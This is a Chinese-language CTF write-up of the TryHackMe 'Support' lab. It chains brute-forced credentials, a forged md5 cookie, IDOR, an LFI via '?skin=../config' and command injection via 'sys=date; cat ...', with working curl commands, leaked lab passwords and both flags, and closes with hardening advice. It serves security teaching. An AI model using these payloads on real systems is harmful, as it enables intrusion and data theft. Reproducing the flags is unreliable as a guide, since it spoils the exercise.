# TryHackMe「Support」靶机渗透测试报告

**目标**：10.48.132.178（TryHackMe Support，中等难度）
**攻击机**：Kali 10.10.10.128（kali/kali），通过 THM OpenVPN 接入
**测试时间**：2026-12-09 10:44 – 11:40 (GMT+8)
**授权**：用户提供的 THM 练习靶机

---

## 一、结论摘要

完整攻陷链路已打通，取得两个 flag：

| Flag | 值 | 获取方式 |
|---|---|---|
| 管理员 Flag | `THM{I_AM_ADMIN999}` | 管理员登录后仪表盘显示 |
| 用户 Flag | `THM{GOT_THE_FLAG001}` | 命令注入读取 `/home/ubuntu/user.txt` |

攻击链：**口令爆破 → 客户端 Cookie 权限伪造 → API IDOR → 皮肤参数 LFI → 管理员登录 → 命令注入 RCE**。

---

## 二、环境准备

- Kali 初始无法访问目标：10.48.132.178 不在本地 VMnet，`ping`/SSH 超时，nmap 只看到伪造的 25/110/143 开放。
- 在 Kali 上启动 THM VPN：`/home/kali/THM/vpn/ap-south-1-3583406017-premium.ovpn`（配置内嵌凭据），获得 `tun0: 192.168.171.44/18`，路由 `10.48.132.178 via 192.168.128.1 dev tun0`。
- 连通后确认：80/tcp Apache 2.4.58 (Ubuntu)，22/tcp OpenSSH 9.6p1。

---

## 三、详细攻击链

### 1. 信息收集与口令爆破

- 目录扫描：`/info.php`（phpinfo）、`/includes/`、`/skins/`、`/layout/`、`/js/`、`/config.php`、`/dashboard.php`、`/api.php`、`/footer.php`。
- 首页为 `Support Operations Panel` 登录框，提示账号 `help@support.thm`。
- 无 SQL 注入（sqlmap 确认 email/password 均不可注入）。
- 使用 rockyou 字典并发爆破：

```bash
curl -s -i -X POST -d "email=help@support.thm&password=snoopy" http://10.48.132.178/
# HTTP/1.1 302 Found → Location: dashboard.php
```

**凭据**：`help@support.thm : snoopy`

### 2. 会话/认证缺陷：Cookie 权限伪造

登录后服务端下发：

```
Set-Cookie: isITUser=68934a3e9455fa72420237eb05902327   # md5("false")
```

该值完全由客户端控制。改为 `md5("true") = b326b5062b2f0e69046810717534cb09` 后，仪表盘出现 **IT Admin Panel → View API**。

```bash
curl -b "PHPSESSID=<valid>; isITUser=b326b5062b2f0e69046810717534cb09" \
     http://10.48.132.178/dashboard.php
```

### 3. IDOR：内部用户 API

`api.php?id=N`（及 `/user/N`）未做对象级授权：

| id | email | admin |
|---|---|---|
| 1 | specialadmin@support.thm | true |
| 2 | IT@support.thm | false |
| 3 | help@support.thm | false |

获得管理员邮箱 `specialadmin@support.thm`。

### 4. 本地文件包含（LFI）：皮肤参数

`dashboard.php?skin=` 白名单看似只允许 default/red/green/blue，实际后端逻辑为：

```php
$requested = realpath('/var/www/html/skins/' . $skin . '.php');
```

使用 `../config` 跳出 skins 目录并自动补全 `.php`：

```bash
curl -b "<cookie>" "http://10.48.132.178/dashboard.php?skin=../config"
```

泄露源码：

```php
$MASTER_PASSWORD = 'support@110';
$SITE_VER = '1.0';
$SITE_NAME = 'support_portal';
```

另通过 RCE 读取 `/var/www/db.php`，得到完整用户表：

- `specialadmin@support.thm : support110`（**注意**：配置中的 `support@110` 是干扰项，实际登录密码为 `support110`）
- `IT@support.thm : ITPass123`
- `help@support.thm : snoopy`

### 5. 管理员登录 → 管理员 Flag

```bash
curl -c /tmp/admin.txt -X POST \
  -d "email=specialadmin@support.thm&password=support110" \
  http://10.48.132.178/
```

仪表盘显示：`THM{I_AM_ADMIN999}`

### 6. 命令注入 RCE → 用户 Flag

管理员页面新增 Date/Time 下拉框，提交 POST 参数 `sys`。服务端仅检查前缀：

```php
if (strpos($sys, 'date') === 0) { $output = shell_exec($sys); }
```

使用分号拼接任意命令：

```bash
curl -b /tmp/admin.txt -X POST --data-urlencode "sys=date; id" \
  http://10.48.132.178/api.php
# uid=33(www-data) gid=33(www-data) groups=33(www-data)

curl -b /tmp/admin.txt -X POST --data-urlencode "sys=date; cat /home/ubuntu/user.txt" \
  http://10.48.132.178/api.php
# THM{GOT_THE_FLAG001}
```

### 7. 后渗透

- 当前身份：`www-data`
- 主机：`tryhackme-2404`，内核 `6.14.0-1018-aws`，Ubuntu 24.04
- 监听端口：80 (Apache)、22 (SSH，仅公钥认证)、127.0.0.53:53
- `sudo -l` 无输出；`/root/root.txt` 不存在；靶机共两个 flag，均已取得。
- 额外用户 `qathm (uid 1001)` 存在但主目录为空，非本靶机路径。

---

## 四、关于「SSRF」的说明

用户提示中包含 SSRF。实测情况：

- `api.php?id=N` 会在服务端请求内部 API `/user/N`，属于**服务端请求 + IDOR**，但 `id` 仅接受数字，无法控制目标 URL。
- 对 `id` 注入完整 URL、`//host`、路径穿越、CRLF、数组类型均无法触发带外连接（Kali nc 监听无回调）。
- `api.php` 和 `dashboard.php` 的 GET/POST 参数经 ffuf 全量爆破，除 `id`/`skin`/`sys` 外无其他参数。
- 结论：本靶机实际利用链中**没有独立的 SSRF 漏洞**；提示中的「SSRF」可能指内部 API 代理行为，或与其他版本混淆。

---

## 五、蓝队加固建议

1. **口令策略**：禁止弱口令，启用失败锁定与 MFA；`help@support.thm:snoopy` 可被 rockyou 秒破。
2. **服务端授权**：`isITUser` 等权限标识绝不能放在客户端 Cookie；改用服务端 Session，并对每次请求做角色校验。
3. **对象级授权**：`/user/<id>` 与 `api.php?id=` 必须校验当前用户是否有权访问该记录。
4. **文件包含**：不要将用户输入拼入 `include/readfile` 路径；使用固定映射白名单（如 skin → 文件），并对 `realpath` 结果做严格前缀校验（本例校验 `/var/www/html` 过宽，允许跳出 skins）。
5. **命令注入**：避免 `shell_exec`；若必须执行命令，使用固定命令数组 + 参数白名单，禁止 `strpos(...,'date')===0` 这种前缀校验。
6. **敏感文件**：`/var/www/db.php`（明文口令）、`info.php` 不应暴露在 Web 根目录；配置文件置于 Web 根之外。
7. **检测**：监控大量登录失败、Cookie 值异常变更、对 `/user/1..N` 的枚举、`skin=../` 路径穿越、以及 `sys=date;` 形式的 POST 请求（Apache access log + WAF 规则）。

---

## 六、证据文件

- `evidence/lfi_config.html` — LFI 读取 config.php
- `evidence/admin_dashboard.html` — 管理员 Flag
- `evidence/user_flag.html` — 用户 Flag
- `evidence/db_php.html` — 用户凭据表
- `evidence/post_exploit.html` — 命令注入后系统信息
- `red-team/` — 自动化七阶段报告与原始数据
